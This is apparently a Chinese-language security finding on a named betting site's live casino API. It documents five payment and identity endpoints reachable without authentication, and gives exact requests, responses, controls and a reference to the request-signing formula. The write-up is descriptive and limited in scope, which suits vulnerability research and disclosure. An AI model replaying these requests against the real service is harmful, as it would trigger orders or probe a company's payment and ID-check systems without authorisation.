# bangbet casino-api 支付面：5 个接口缺失鉴权（匿名空体可达）

信封格式（全站统一，Spring 风格）：

```json
{"result":1,"info":null,"data":{},"arrs":null,"success":true}
```
- `result:1` + `success:true` = 业务成功
- `result:0` + `info:"403 Forbidden"` = 登录门禁拦截
- `result:500` + `info:"The system is busy, please try again later."` + 404/107B = 路由未映射

## 前置条件
- 零凭据：不需要账号、Cookie、`token`/`time`/`r` 签名头（匿名 token 与 secretKey 为空）
- 执行机有系统代理时必须 `--noproxy '*'`（代理会改写体积/状态码，破坏 107B 判据）
- 只做定性：每端点最多 1 次缺参 GET + 1 次空体 POST，避免产生真实订单噪声

## 基线：区分「未映射」与「已映射但请求不完整」
```http
GET /api/nonexistent_zz9567 HTTP/1.1
Host: casino-api.bangbet.com
```
```http
HTTP/1.1 404
{"result":500,"info":"The system is busy, please try again later.","data":null,"arrs":null,"success":false}
```
→ 不存在路径 = **404 + 107B**；已映射但缺参 = **200 + 107B** 同款信封。两者体积相同、状态码不同，必须用状态码区分。

## 阳性 1（核心）：匿名进入 M-Pesa 下单逻辑并取得 orderNo
```http
POST /api/payments/mpesa/onlinePay/minimpesa HTTP/1.1
Host: casino-api.bangbet.com
Accept: application/json
Content-Type: application/json; charset=utf-8
Content-Length: 2

{}
```
```http
HTTP/1.1 200
{"result":1,"info":null,"data":{"orderNo":"ad015dcd-c06c-42bb-bc70-9ec0ea9e082e"},"arrs":null,"success":true}
```
判据：`result:1` 且 `data.orderNo` 为 UUID → 请求已穿过鉴权进入下单handler。

## 阳性 2：匿名读取真实支付渠道（Paystack USSD 银行）配置
```http
GET /api/payments/paystack/deposit/ussds HTTP/1.1
Host: casino-api.bangbet.com
Accept: application/json
```
```http
HTTP/1.1 200
{"result":1,"info":null,"data":[{"bankName":"Guaranty Trust Bank","type":"737"},{"bankName":"United Bank For Africa","type":"919"}],"arrs":null,"success":true}
```
`type` 即 USSD 短码（737=GTB、919=UBA），属真实渠道配置而非桩数据。

## 阳性 3：匿名提现校验标志
```http
GET /api/payments/opay/withdraw/check
GET /api/payments/palm/check/history
```
两条均 `HTTP 200`、60B、`{"result":1,"info":null,"data":1,...,"success":true}`（GET 与空体 POST 结果一致）。

## 阳性 4：匿名 NIN 核查入口
```http
POST /api/center/checkNinInfo HTTP/1.1
Host: casino-api.bangbet.com
Content-Type: application/json

{}
```
```http
HTTP/1.1 200
{"result":1,"info":null,"data":null,"arrs":null,"success":true}
```
空体成功但 `data:null`，说明只进了参数校验前的分支，未证明可查真实 NIN —— 属入口未鉴权，不是数据泄露。

## 阴性对照：同一支付模块确实存在鉴权（排除「全局放行」误判）
```http
POST /api/payments/depositResult HTTP/1.1
Host: casino-api.bangbet.com
Content-Type: application/json
Content-Length: 2

{}
```
```http
HTTP/1.1 200
{"result":0,"info":"403 Forbidden","data":null,"arrs":null,"success":false}
```
同样 200+75B 的还有 `/api/payments/freeWithdrawInfo`。另 13 条支付路径回同一 403，说明门禁在，上述 5 条是漏配而非控制器整体无鉴权。

## 证伪条件
- 在无 `token/time/r` 且无 Cookie 下，上述任一请求回 `result:0` / `403` / `1007 illegal token` / `404` → 「匿名可达」不成立
- 补齐合法参数后 `minimpesa` 不再回 `orderNo` 且报鉴权错 → 「业务逻辑可被匿名触达」的判断需修正

## 边界（未验证，别当结论用）
- 订单是否真正落库、是否产生 STK 推送：未验证
- 能否用 orderNo 横向读取他人订单：未验证
- 受每端点 ≤2 次硬约束，未做参数补齐与遍历

## 同源情报
支付面签名算法（`r=md5(token+secretKey+time+u+md5(s))`，匿名时 token/secretKey 为空可自算）与 72 条 `/api/payments/*` 路由的匿名可达分类，见 kb 条目 `bangbet-casino-api-支付面-api-payments-请求签名算法与-72-路由匿名可达矩阵`（id=1599）。